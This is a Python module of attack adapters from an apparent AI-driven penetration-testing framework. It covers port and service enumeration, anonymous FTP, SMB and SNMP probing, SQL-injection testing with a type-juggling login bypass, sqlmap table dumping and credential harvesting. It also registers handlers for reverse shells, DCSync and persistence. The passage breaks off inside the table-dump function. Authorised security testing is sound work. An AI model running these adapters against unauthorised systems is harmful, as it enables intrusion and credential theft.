"""Bounded adapters for the intent types in :mod:`aiszx.offensive.intents`.

Each adapter is a thin, auditable translation from an approved intent to one command plus a parser.
They are not modules: they never run automatically and they never chain commands.
"""

from __future__ import annotations

import hashlib
import html
import json
import re
import secrets
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlparse, urlunparse

from aiszx.core import paths
from aiszx.modules.base import Command
from aiszx.offensive.intents import IntentError
from aiszx.offensive.models import AssetCandidate, Intent, IntentFact
from aiszx.offensive.oob import get_oob_server
from aiszx.offensive.techniques import Technique, get_techniques
from aiszx.offensive.tools.base import ToolContext, ToolOutcome, parse_json_lines
from aiszx.parsers.nmap_xml import NmapService, parse_nmap_xml_file

SAFE_EXEC_COMMANDS = ("id", "whoami", "hostname")


def _technique(name: str) -> Technique | None:
    """Look up a named attack technique from the shared registry.

    Payloads and detection markers live in ``config/techniques.yaml`` so they are reusable across
    targets and readable by the LLM navigator, instead of being hardcoded per adapter.
    """
    return get_techniques().get(name)


def _payloads_with_override(defaults: tuple[str, ...], override: str | None) -> list[str]:
    """Technique payloads with an optional analyst/LLM-proposed payload tried first."""
    payloads = list(defaults)
    if override and override not in payloads:
        payloads.insert(0, override)
    return payloads


def _excerpt(text: str, limit: int = 400) -> str:
    """A bounded, control-free excerpt of a response body, safe to show the LLM navigator."""
    if not text:
        return ""
    cleaned = re.sub(r"[\x00-\x1f\x7f]", " ", text)
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned[:limit]


def execute(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    """Run one intent's bounded command and parse it.

    This is deliberately database-free: it builds the command, runs the subprocess and parses the
    output, and returns the outcome. The caller records preconditions, the attempt and any resulting
    assets on its own (single-writer) thread, so ``execute`` is safe to run from a worker thread.
    """
    handler = {
        "http_probe": http_probe,
        "port_scan": port_scan,
        "ftp_enum": ftp_enum,
        "smb_enum": smb_enum,
        "snmp_enum": snmp_enum,
        "service_enum": service_enum,
        "ssh_enum": _service_nse_enum,
        "ldap_enum": _service_nse_enum,
        "mysql_enum": _service_nse_enum,
        "nfs_enum": _service_nse_enum,
        "redis_enum": _service_nse_enum,
        "mongodb_enum": _service_nse_enum,
        "smtp_enum": _service_nse_enum,
        "mssql_enum": _service_nse_enum,
        "rdp_enum": _service_nse_enum,
        "rpc_enum": _service_nse_enum,
        "content_discovery": content_discovery,
        "vuln_scan": vuln_scan,
        "sqli_test": sqli_test,
        "sqli_dump": sqli_dump,
        "cmd_injection_test": cmd_injection_test,
        "xss_test": xss_test,
        "ssti_test": ssti_test,
        "lfi_test": lfi_test,
        "ssrf_test": ssrf_test,
        "nosqli_test": nosqli_test,
        "idor_test": idor_test,
        "xxe_test": xxe_test,
        "jwt_test": jwt_test,
        "deserialization_test": deserialization_test,
        "vhost_discovery": vhost_discovery,
        "upload_test": upload_test,
        "mimikatz_dump": mimikatz_dump,
        "windows_privesc_check": windows_privesc_check,
        "hash_crack": hash_crack,
        "ssh_privesc_check": ssh_privesc_check,
        "mattermost_harvest": mattermost_harvest,
        "exploit_check": exploit_check,
        "exploit_run": exploit_run,
        "credential_validation": credential_validation,
        "bruteforce": bruteforce,
        "authenticated_scan": authenticated_scan,
        "web_login": web_login,
        "lateral_exec": lateral_exec,
        "kerberoast": kerberoast,
        "ad_recon": ad_recon,
        "pass_the_hash": pass_the_hash,
        "dcsync": dcsync,
        "gmsa_read": gmsa_read,
        "laps_read": laps_read,
        "adcs_enrol": adcs_enrol,
        "rce_command": rce_command,
        "post_recon": post_recon,
        "local_privesc_check": local_privesc_check,
        "reverse_shell": reverse_shell,
        "post_session": post_session,
        "local_exploit": local_exploit,
        "custom_command": custom_command,
        "custom_poc": custom_command,
        "persistence": _persistence,
    }.get(intent.type)
    if handler is None:
        raise IntentError(f"no adapter for intent type {intent.type!r}")
    return handler(intent, ctx)


def custom_command(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    """Run a novel, operator/LLM-supplied command inside the ephemeral sandbox.

    ``custom_command`` is the one intent whose argv is not a pre-approved catalogue shape, so it
    runs only in the sandbox, with egress through the recording proxy. The validator already
    requires ``offensive.sandbox.enabled``; this adapter is the second line of defence and builds
    the ``docker run`` command through the normal tool boundary — it never runs on the host.
    """
    sandbox = ctx.app.config.offensive.sandbox
    if not sandbox.enabled:
        raise IntentError("custom_command is sandbox-only and offensive.sandbox.enabled is false")
    from aiszx.offensive.sandbox import docker_run_argv

    out = ctx.artifact_dir(intent)
    host = _bare_host(intent.target)
    argv = intent.payload.get("argv") or []
    docker_argv = docker_run_argv(
        image=sandbox.image, argv=argv, proxy=sandbox.proxy,
        scope_host=host, evidence_dir=str(out), network=sandbox.network,
    )
    cmd = Command(label=intent.type, tool="docker", argv=docker_argv, targets=[host],
                  timeout=ctx.app.config.offensive.timeouts.get(intent.type, 120))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    creds, hashes = _harvest_creds_and_hashes(text, host, "custom_command")
    for c in creds:
        result.assets.append(c)
    for h in hashes:
        result.assets.append(h)
    result.sensitive = bool(creds or hashes)
    result.facts.append(IntentFact("custom_command.completed",
                                   {"argv": argv, "credentials": len(creds), "hashes": len(hashes)}))
    return result


# -- web ---------------------------------------------------------------------
def http_probe(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    headers = out / "headers.txt"
    body = out / "body.bin"
    cookie = _cookie(ctx, urlparse(url).hostname)
    argv = [
        "-sS", "-k", "--max-redirs", "0", "--path-as-is",
        "--connect-timeout", "10", "--max-time", "20", "--max-filesize", "2097152",
        "-A", "Aiszxen/1.0 (scope-checked offensive assessment)",
        "-D", str(headers), "-o", str(body), "-w", "%{http_code}\\n%{content_type}\\n%{size_download}\\n%{url_effective}\\n",
    ]
    if cookie:
        argv += ["-H", f"Cookie: {cookie}"]
    argv += [url]
    cmd = Command(
        label="http_probe",
        tool="curl",
        argv=argv,
        targets=[urlparse(url).hostname or url],
        timeout=ctx.app.config.offensive.timeouts.get("http_probe", 30),
        env={"CURL_HOME": str(out)},
    )
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    header_text = ctx.read_text(headers, 256_000)
    body_text = ctx.read_text(body, 524_288)
    raw_stats = ctx.read_text(result.stdout_path, 4_096).splitlines()
    status = _int(raw_stats[0]) if raw_stats else None
    content_type = (raw_stats[1] if len(raw_stats) > 1 else "").strip()
    size = _int(raw_stats[2]) if len(raw_stats) > 2 else None
    effective = (raw_stats[3] if len(raw_stats) > 3 else url).strip()
    title = _title(body_text)
    server = _header(header_text, "server")
    location = _header(header_text, "location")
    powered = _header(header_text, "x-powered-by")
    value = {"url": effective or url, "status": status, "content_type": content_type, "size": size,
             "title": title, "server": server, "location": location, "x_powered_by": powered,
             "headers_file": headers.name, "body_file": body.name}
    result.summary = f"HTTP {status or '?'} {content_type or ''} {('title=' + title) if title else ''}".strip()
    result.facts.append(IntentFact("http.status", value, "http_probe"))
    result.assets.append(AssetCandidate("endpoint", effective or url, value))
    if status in (401, 403) or (status and 300 <= status < 400 and location and "login" in location.lower()):
        result.assets.append(AssetCandidate("auth_required", f"auth:http:{effective or url}",
                                            {"service": "http", "url": effective or url,
                                             "reason": f"HTTP {status}" if status in (401, 403) else "login redirect"}))
    base_host = urlparse(effective or url).hostname
    for form in _extract_forms(body_text, effective or url)[:10]:
        result.assets.append(AssetCandidate("parameter", f"form:{form['url']}:{form['method'].lower()}", form))
        names = {f["name"].lower() for f in form["fields"]}
        if any(n in names for n in _USERNAME_FIELDS) and any(n in names for n in _PASSWORD_FIELDS):
            result.assets.append(AssetCandidate("auth_required", f"auth:http:{form['url']}",
                                                {"service": "http", "url": form["url"],
                                                 "reason": "login form", "login_form": True}))
    for link in _extract_links(body_text, effective or url)[:20]:
        if urlparse(link).hostname != base_host:
            continue  # stay on the checked host
        result.assets.append(AssetCandidate("endpoint", link, {"url": link, "status": None, "discovered": "link"}))
    if server:
        result.assets.append(AssetCandidate("technology", f"technology:server:{server}", {"name": server, "source": "header"}))
    if powered:
        result.assets.append(AssetCandidate("technology", f"technology:powered-by:{powered}", {"name": powered, "source": "header"}))
    if status and 300 <= status < 400 and location:
        result.limitations.append(f"redirect to {location} not followed (keeps execution inside the checked host)")
    result.artifacts = {"status": status, "content_type": content_type, "title": title,
                        "headers": headers.name, "body": body.name}
    return result


# -- service discovery & enumeration -----------------------------------------
def port_scan(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = intent.target
    out = ctx.artifact_dir(intent)
    xml = out / "nmap.xml"
    cmd = Command(
        label="port_scan", tool="nmap",
        argv=["-Pn", "-sT", "-sV", "-p-", "--min-rate", "1000", "--max-retries", "1",
              "--open", "-oX", str(xml), "-oN", str(out / "nmap.txt"), host],
        targets=[_bare_host(host)],
        timeout=ctx.app.config.offensive.timeouts.get("port_scan", 600),
    )
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    run = parse_nmap_xml_file(xml)
    if run.parse_error:
        result.limitations.append(f"nmap output could not be fully parsed: {run.parse_error}")
    open_ports: list[dict] = []
    seen: set[str] = set()
    for h in run.hosts:
        address = h.address or host
        for port in h.ports:
            if port.state != "open":
                continue
            svc = port.service or NmapService()
            key = f"{address}:{port.port}/{port.protocol}"
            if key in seen:
                continue
            seen.add(key)
            value = {"host": address, "port": port.port, "protocol": port.protocol,
                     "state": port.state, "service": svc.name, "product": svc.product,
                     "version": svc.version, "extrainfo": svc.extrainfo}
            open_ports.append(value)
            result.assets.append(AssetCandidate("service", key, value))
    result.summary = f"port scan on {host}: {len(open_ports)} open TCP port(s)"
    result.facts.append(IntentFact("service.discovered", {"host": host, "ports": open_ports}, "port_scan"))
    result.artifacts = {"open_ports": len(open_ports), "results": xml.name}
    if not open_ports:
        result.limitations.append("no open TCP ports detected (host may filter connect probes)")
    return result


def ftp_enum(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = intent.target
    out = ctx.artifact_dir(intent)
    listing = out / "ftp-listing.txt"
    url = f"ftp://{host}/"
    cmd = Command(
        label="ftp_enum", tool="curl",
        argv=["-s", "--connect-timeout", "10", "--max-time", "30",
              "--user", "anonymous:anonymous", "--list-only", "-o", str(listing), url],
        targets=[_bare_host(host)],
        timeout=ctx.app.config.offensive.timeouts.get("ftp_enum", 90),
    )
    result = ctx.run(cmd, out_dir=out)
    if result.exit_code == 67:  # curl: FTP login denied
        result.status = "ok"
        result.summary = f"anonymous FTP on {host} not permitted"
        result.limitations.append("anonymous access is disabled; authenticated FTP needs credentials not available to the planner")
        result.artifacts = {"allowed": False}
        result.assets.append(AssetCandidate("auth_required", f"auth:ftp:{host}",
                                            {"service": "ftp", "host": host, "reason": "anonymous denied"}))
        return result
    if not result.succeeded:
        return result
    text = ctx.read_text(listing, 512_000)
    entries = _ftp_entries(text)
    harvested = _ftp_harvest(ctx, host, out, entries)
    for cred in harvested:
        result.assets.append(AssetCandidate(
            "credential", f"credential:harvested:{_bare_host(host)}:{cred['username']}",
            {"username": cred["username"], "password": cred["password"], "host": _bare_host(host),
             "source": "ftp", "candidate": True, "valid": None}, sensitive=True))
    value = {"type": "ftp_anonymous", "host": host, "allowed": True, "entries": entries}
    result.assets.append(AssetCandidate("finding", f"ftp:anonymous:{host}", value))
    result.facts.append(IntentFact("ftp.anonymous", value, "ftp_enum"))
    result.summary = f"anonymous FTP on {host}: {len(entries)} entrie(s) listed" + (
        f", {len(harvested)} credential candidate(s)" if harvested else "")
    result.artifacts = {"allowed": True, "entries": len(entries), "credentials": len(harvested), "results": listing.name}
    result.sensitive = bool(harvested)
    return result


def smb_enum(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    cmd = Command(
        label="smb_enum", tool="smbclient",
        argv=["-N", "-L", f"//{host}", "-g"],
        targets=[host],
        timeout=ctx.app.config.offensive.timeouts.get("smb_enum", 90),
    )
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        result.status = "ok"
        result.summary = f"SMB share listing on {host} failed (no anonymous access?)"
        result.limitations.append("anonymous/guest SMB access is not available")
        result.artifacts = {"shares": 0}
        result.assets.append(AssetCandidate("auth_required", f"auth:smb:{host}",
                                            {"service": "smb", "host": host, "reason": "no anonymous access"}))
        return result
    text = ctx.read_text(result.stdout_path, 512_000) + "\n" + ctx.read_text(result.stderr_path, 128_000)
    shares = _smb_shares(text)
    harvested = _smb_harvest(ctx, host, out, shares)
    for cred in harvested:
        result.assets.append(AssetCandidate(
            "credential", f"credential:harvested:{host}:{cred['username']}",
            {"username": cred["username"], "password": cred["password"], "host": host,
             "source": "smb", "candidate": True, "valid": None}, sensitive=True))
    value = {"type": "smb_anonymous", "host": host, "shares": shares}
    result.assets.append(AssetCandidate("finding", f"smb:shares:{host}", value))
    result.facts.append(IntentFact("smb.shares", value, "smb_enum"))
    result.summary = f"SMB shares on {host}: {len(shares)} listed" + (
        f", {len(harvested)} credential candidate(s)" if harvested else "")
    result.artifacts = {"shares": len(shares), "credentials": len(harvested)}
    result.sensitive = bool(harvested)
    if not shares:
        result.limitations.append("no non-administrative shares exposed anonymously")
    return result


def snmp_enum(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    cmd = Command(
        label="snmp_enum", tool="snmpwalk",
        argv=["-v", "2c", "-c", "public", host, "1.3.6.1.2.1.1.1.0"],
        targets=[host],
        timeout=ctx.app.config.offensive.timeouts.get("snmp_enum", 90),
    )
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        result.status = "ok"
        result.summary = f"SNMP walk on {host} returned nothing"
        result.limitations.append("the public community string did not respond")
        result.artifacts = {"responded": False}
        return result
    text = ctx.read_text(result.stdout_path, 64_000)
    value = {"type": "snmp_public", "host": host, "sysdescr": text.strip()[:2000]}
    result.assets.append(AssetCandidate("finding", f"snmp:public:{host}", value))
    result.facts.append(IntentFact("snmp.public", value, "snmp_enum"))
    result.summary = f"SNMP public community on {host} responded"
    result.artifacts = {"responded": True}
    return result


def service_enum(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = intent.target
    ports = intent.payload.get("ports") or []
    out = ctx.artifact_dir(intent)
    xml = out / "service-enum.xml"
    cmd = Command(
        label="service_enum", tool="nmap",
        argv=["-Pn", "-sV", "-sC", "-p", ",".join(str(p) for p in ports),
              "-oX", str(xml), "-oN", str(out / "service-enum.txt"), host],
        targets=[_bare_host(host)],
        timeout=ctx.app.config.offensive.timeouts.get("service_enum", 600),
    )
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    run = parse_nmap_xml_file(xml)
    if run.parse_error:
        result.limitations.append(f"nmap output could not be fully parsed: {run.parse_error}")
    n_findings = 0
    harvested: list[dict] = []
    seen: set[tuple[str, str]] = set()
    for h in run.hosts:
        address = h.address or host
        for port in h.ports:
            for script_id, output in port.scripts.items():
                value = {"type": "nse", "host": address, "port": port.port,
                         "protocol": port.protocol, "script": script_id,
                         "output": _clip(output, 4000)}
                result.assets.append(AssetCandidate("finding", f"nse:{address}:{port.port}:{script_id}", value))
                result.facts.append(IntentFact("service.enum", value, "service_enum"))
                n_findings += 1
                for cred in _harvest_credentials(output):
                    if (cred["username"], cred["password"]) in seen:
                        continue
                    seen.add((cred["username"], cred["password"]))
                    harvested.append(cred)
    for cred in harvested:
        result.assets.append(AssetCandidate(
            "credential", f"credential:harvested:{host}:{cred['username']}",
            {"username": cred["username"], "password": cred["password"], "host": host,
             "source": "service_enum", "candidate": True, "valid": None}, sensitive=True))
    result.summary = f"service enum on {host}: {n_findings} script result(s)" + (
        f", {len(harvested)} credential candidate(s)" if harvested else "")
    result.artifacts = {"findings": n_findings, "credentials": len(harvested), "results": xml.name}
    result.sensitive = bool(harvested)
    return result


_NSE_ENUM_SCRIPTS = {
    "ssh_enum": ["ssh-auth-methods", "ssh2-enum-algos"],
    "ldap_enum": ["ldap-rootdse", "ldap-search"],
    "mysql_enum": ["mysql-empty-password", "mysql-info"],
    "nfs_enum": ["nfs-showmount", "nfs-ls"],
    "redis_enum": ["redis-info"],
    "mongodb_enum": ["mongodb-info"],
    "smtp_enum": ["smtp-enum-users"],
    "mssql_enum": ["ms-sql-empty-password", "ms-sql-info"],
    "rdp_enum": ["rdp-ntlm-info"],
    "rpc_enum": ["rpcinfo"],
}


def _service_nse_enum(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    label = intent.type
    scripts = _NSE_ENUM_SCRIPTS.get(label)
    if not scripts:
        raise IntentError(f"no NSE scripts for {label!r}")
    host = _bare_host(intent.target)
    port = _port_of(intent.target)
    out = ctx.artifact_dir(intent)
    xml = out / f"{label}.xml"
    argv = ["-Pn", "-sV", "--script", ",".join(scripts), "-p", str(port),
            "-oX", str(xml), "-oN", str(out / f"{label}.txt"), host]
    cmd = Command(label=label, tool="nmap", argv=argv, targets=[host],
                  timeout=ctx.app.config.offensive.timeouts.get(label, 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    run = parse_nmap_xml_file(xml)
    chunks = []
    for h in run.hosts:
        for p in h.ports:
            for sid, text in p.scripts.items():
                chunks.append(f"[{sid}]\n{text}")
    combined = "\n".join(chunks)
    value = {"type": label, "host": host, "port": port, "output": _clip(combined, 4000)}
    result.assets.append(AssetCandidate("finding", f"nse:{host}:{port}:{label}", value))
    result.facts.append(IntentFact(f"{label}.result", value, label))
    result.summary = f"{label} on {host}:{port}: {len(chunks)} script result(s)"
    result.artifacts = {"results": xml.name}
    if not chunks:
        result.limitations.append("the script returned no output (service may not respond to the probe)")
    return result


def _parse_gobuster(text: str) -> list[dict]:
    found = []
    for line in text.splitlines():
        m = re.match(r"^\s*(/\S*)\s+\(Status:\s*(\d{3})\)(?:\s+\[Size:\s*(\d+)\])?", line)
        if not m:
            continue
        path, status, size = m.group(1), int(m.group(2)), _int(m.group(3))
        found.append({"path": path, "status": status, "size": size})
    return found


def content_discovery(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    wordlists = _wordlists(ctx)
    if not wordlists:
        return ToolOutcome(status="failed", summary="no content-discovery wordlist found",
                           error="set offensive.wordlist or install a wordlist (dirb/seclists)",
                           limitations=["no content discovery ran"])
    host = urlparse(url).hostname or url
    per_run = min(ctx.app.config.offensive.timeouts.get("content_discovery", 600), 180)
    found: list[dict] = []
    used = None
    outcome = ToolOutcome(status="ok")
    for index, wordlist in enumerate(wordlists, 1):
        results = out / f"gobuster-{index}.txt"
        argv = ["dir", "-u", url, "-w", str(wordlist), "-q", "-k", "--no-error", "-t", "10",
                "--timeout", "10s", "-o", str(results)]
        cookie = _cookie(ctx, host)
        if cookie:
            argv += ["-H", f"Cookie: {cookie}"]
        cmd = Command(label="content_discovery", tool="gobuster",
                      argv=argv, targets=[host], timeout=per_run)
        outcome = ctx.run(cmd, out_dir=out)
        if not outcome.succeeded:
            continue
        parsed = _parse_gobuster(ctx.read_text(results, 1_000_000))
        found.extend(parsed)
        if parsed:
            used = wordlist.name
            break
    if not outcome.succeeded and not found:
        return outcome
    for item in found:
        full = url.rstrip("/") + item["path"]
        outcome.assets.append(AssetCandidate("endpoint", full, {
            "url": full, "status": item["status"], "size": item["size"], "source": "content_discovery"}))
    git = _technique("git_dir_exposure")
    if git is not None and git.payloads:
        for path in git.payloads:
            probe_url = url.rstrip("/") + path
            body = out / "git-exposure.body"
            probe = ctx.run(Command(label="content_discovery", tool="curl",
                                    argv=["-sS", "-k", "--max-time", "15", "-o", str(body),
                                          "-w", "%{http_code}", probe_url],
                                    targets=[host],
                                    timeout=ctx.app.config.offensive.timeouts.get("content_discovery", 600)),
                            out_dir=out)
            if probe.status in ("unavailable", "timeout", "cancelled", "scope"):
                return probe
            if not probe.succeeded:
                continue
            status = _int(ctx.read_text(probe.stdout_path, 4096).strip())
            if status and 200 <= status < 400:
                outcome.assets.append(AssetCandidate("endpoint", probe_url, {
                    "url": probe_url, "status": status, "source": "git_exposure", "git": True}))
                outcome.assets.append(AssetCandidate("vulnerability", f"git:{probe_url}", {
                    "type": "git_exposure", "url": probe_url, "status": status,
                    "severity": "high", "evidence": f"{probe_url} is reachable (HTTP {status})"}))
                outcome.facts.append(IntentFact("http.git_exposed",
                                                {"url": probe_url, "status": status}, "content_discovery"))
    outcome.summary = (f"content discovery on {url}: {len(found)} path(s) returned a response"
                       + (f" (wordlist {used})" if used else ""))
    outcome.facts.append(IntentFact("web.paths",
                                    {"url": url, "paths": found[:500], "count": len(found)}, "content_discovery"))
    if not found:
        outcome.limitations.append("every tried wordlist found no paths; this is not proof that none exist")
        outcome.limitations.append("tried: " + ", ".join(p.name for p in wordlists))
    outcome.artifacts = {"count": len(found), "wordlist": used}
    return outcome


def vuln_scan(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    findings = out / "nuclei.jsonl"
    severities = intent.payload.get("severities") or list(ctx.app.config.offensive.nuclei_severities)
    argv = ["-u", url, "-jsonl", "-o", str(findings), "-silent", "-no-color",
            "-severity", ",".join(map(str, severities)), "-rate-limit", "50", "-timeout", "10",
            "-retries", "1", "-etags", "intrusive,bruteforce,fuzz,dos"]
    templates = ctx.app.config.offensive.nuclei_templates
    if templates:
        argv += ["-t", templates]
    cmd = Command(label="vuln_scan", tool="nuclei", argv=argv,
                  targets=[urlparse(url).hostname or url],
                  timeout=ctx.app.config.offensive.timeouts.get("vuln_scan", 900))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    rows = parse_json_lines(ctx.read_text(findings, ctx.app.config.offensive.max_output_bytes))
    seen = set()
    for row in rows:
        info = row.get("info") if isinstance(row.get("info"), dict) else {}
        template = row.get("template-id") or row.get("templateID") or info.get("template-id") or "unknown"
        matched = row.get("matched-at") or row.get("matched") or row.get("host") or url
        classification = info.get("classification") if isinstance(info.get("classification"), dict) else {}
        cve = row.get("cve-id") or row.get("cve") or classification.get("cve-id")
        if isinstance(cve, list):
            cve = ",".join(str(c) for c in cve)
        key = f"{template}:{matched}"
        if key in seen:
            continue
        seen.add(key)
        value = {"type": "nuclei", "template": template, "name": info.get("name") or template,
                 "severity": info.get("severity") or "info", "url": matched, "host": urlparse(matched).hostname,
                 "cve": _first_cve(cve), "description": (info.get("description") or "")[:2000],
                 "reference": info.get("reference") or [], "matcher": row.get("matcher-name")}
        result.assets.append(AssetCandidate("vulnerability", f"vuln:{key}", value))
        result.facts.append(IntentFact("vulnerability.observed", value, "vuln_scan"))
    result.summary = f"nuclei on {url}: {len(seen)} finding(s)"
    if not rows:
        result.limitations.append("no findings from the selected template set; this does not prove the absence of vulnerabilities")
    result.artifacts = {"findings": len(seen), "results": findings.name}
    return result


def sqli_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    host = urlparse(url).hostname or url
    # Type-juggling authentication bypass (PHP loose-comparison magic hashes) against a login form.
    juggle_confirmed: dict | None = None
    juggle = _technique("type_juggling_bypass")
    data = intent.payload.get("data")
    if juggle is not None and juggle.payloads and data:
        fields = parse_qsl(data, keep_blank_values=True)
        username_field = _username_field(fields)
        password_field = _password_field(fields)
        if username_field and password_field:
            for value in juggle.payloads:
                body = urlencode([(k, value if k == password_field else "admin" if k == username_field else "x")
                                  for k, _ in fields])
                headers_file = out / "juggle.headers"
                body_file = out / "juggle.body"
                probe = ctx.run(Command(label="sqli_test", tool="curl",
                                        argv=["-sS", "-k", "--max-time", "20", "-X", "POST", "-d", body,
                                              "-D", str(headers_file), "-o", str(body_file),
                                              "-w", "%{http_code}", url],
                                        targets=[host],
                                        timeout=ctx.app.config.offensive.timeouts.get("sqli_test", 600)),
                                out_dir=out)
                if probe.status in ("unavailable", "timeout", "cancelled", "scope"):
                    return probe
                if not probe.succeeded:
                    continue
                status = _int(ctx.read_text(probe.stdout_path, 4096).strip())
                headers = ctx.read_text(headers_file, 256_000)
                body_text = ctx.read_text(body_file, 512_000)
                if _auth_bypass(status, _header(headers, "location"), body_text, juggle.error_markers):
                    juggle_confirmed = {"payload": value}
                    break
    sql_error = None
    if data:
        fields = parse_qsl(data, keep_blank_values=True)
        if fields:
            probe_body = urlencode([(k, "'" if i == 0 else v) for i, (k, v) in enumerate(fields)])
            err_h = out / "sqli-error.headers"
            err_b = out / "sqli-error.body"
            probe = ctx.run(Command(label="sqli_test", tool="curl",
                                    argv=["-sS", "-k", "--max-time", "20", "-X", "POST", "-d", probe_body,
                                          "-D", str(err_h), "-o", str(err_b), "-w", "%{http_code}", url],
                                    targets=[host],
                                    timeout=ctx.app.config.offensive.timeouts.get("sqli_test", 600)),
                            out_dir=out)
            if probe.status not in ("unavailable", "timeout", "cancelled", "scope") and probe.succeeded:
                err_text = ctx.read_text(err_b, 512_000)
                if re.search(r"SQLSTATE|syntax error|You have an error in your SQL syntax|MariaDB|MySQL|ORA-[0-9]+|PostgreSQL",
                             err_text, re.I):
                    sql_error = {"url": url,
                                 "dbms": "mysql" if re.search(r"mariadb|mysql", err_text, re.I) else None}
    technique = intent.payload.get("technique") or ctx.app.config.offensive.sqli.technique
    level = ctx.app.config.offensive.sqli.level
    risk = ctx.app.config.offensive.sqli.risk
    argv = ["-u", url, "--batch", f"--level={level}", f"--risk={risk}", "--threads=1",
            "--timeout=10", "--retries=1", f"--technique={technique}", "--output-dir", str(out / "sqlmap")]
    cookie = _cookie(ctx, host)
    if cookie:
        argv += ["--cookie", cookie]
    if data:
        argv += ["--data", data]
    cmd = Command(label="sqli_test", tool="sqlmap", argv=argv,
                  targets=[host], timeout=ctx.app.config.offensive.timeouts.get("sqli_test", 600))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        if juggle_confirmed is not None:
            result.assets.append(AssetCandidate("vulnerability", f"type_juggling:{url}", {
                "type": "type_juggling", "url": url, "parameter": "password",
                "payload": juggle_confirmed["payload"], "severity": "high",
                "evidence": "a PHP loose-comparison magic hash bypassed authentication"}))
            result.facts.append(IntentFact("sqli.type_juggling", result.assets[-1].value, "sqli_test"))
            result.summary = f"type-juggling authentication bypass confirmed on {url}"
            result.artifacts = {"vulnerable": True, "type": "type_juggling"}
            result.status = "ok"
            result.sensitive = True
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    vulnerable = bool(re.search(r"is vulnerable|parameter .* is injectable|sqlmap identified the following injection point", text, re.I))
    parameter = None
    match = re.search(r"Parameter:\s*([^\s(]+)", text, re.I)
    if match:
        parameter = match.group(1)
    dbms = None
    match = re.search(r"back-end DBMS:\s*([^\n]+)", text, re.I)
    if match:
        dbms = match.group(1).strip()
    if vulnerable:
        value = {"type": "sqli", "url": url, "parameter": parameter, "dbms": dbms,
                 "data": data or "", "severity": "high",
                 "evidence": "sqlmap reported an injectable parameter"}
        result.assets.append(AssetCandidate("vulnerability", f"sqli:{url}:{parameter or 'parameter'}", value))
        result.facts.append(IntentFact("sqli.confirmed", value, "sqli_test"))
        result.summary = f"SQL injection confirmed on {url}" + (f" parameter {parameter}" if parameter else "")
    else:
        result.summary = f"no SQL injection confirmed on {url}"
        result.limitations.append("a bounded sqlmap run cannot prove absence of injection")
    if sql_error and not vulnerable:
        result.facts.append(IntentFact("sqli.error_disclosed", sql_error, "sqli_test"))
        result.summary = f"SQL error disclosed on {url} (likely error-based SQLi; sqlmap did not confirm)"
    if juggle_confirmed is not None:
        result.assets.append(AssetCandidate("vulnerability", f"type_juggling:{url}", {
            "type": "type_juggling", "url": url, "parameter": "password",
            "payload": juggle_confirmed["payload"], "severity": "high",
            "evidence": "a PHP loose-comparison magic hash bypassed authentication"}))
        result.facts.append(IntentFact("sqli.type_juggling", result.assets[-1].value, "sqli_test"))
        result.summary += "; type-juggling authentication bypass confirmed"
    result.artifacts = {"vulnerable": vulnerable, "parameter": parameter, "dbms": dbms,
                        "type_juggling": juggle_confirmed is not None}
    return result


def sqli_dump(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    host = urlparse(url).hostname or url
    data = intent.payload.get("data")
    table = (intent.payload.get("table") or "users").strip()
    limit = int(intent.payload.get("limit", 20))
    technique = intent.payload.get("technique") or ctx.app.config.offensive.sqli.technique
    # Time-based (T), stacked (S) and inline (Q) extraction are too slow/risky for a bounded dump;
    # keep only the fast extraction techniques (boolean/error/union).
    technique = "".join(ch for ch in technique.upper() if ch in "BEU") or "BEU"
    level = ctx.app.config.offensive.sqli.level
    risk = ctx.app.config.offensive.sqli.risk
    argv = ["-u", url, "--batch", f"--data={data}", "--dump", "-T", table,
            f"--technique={technique}", f"--level={level}", f"--risk={risk}",
            f"--stop={limit}", "--threads=1", "--timeout=10", "--retries=1",
            "--output-dir", str(out / "sqlmap")]
    cookie = _cookie(ctx, host)
    if cookie:
        argv += ["--cookie", cookie]
    cmd = Command(label="sqli_dump", tool="sqlmap", argv=argv, targets=[host],
                  timeout=ctx.app.config.offensive.timeouts.get("sqli_dump", 300))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    hashes = _extract_hashes(text)
    for rec in hashes:
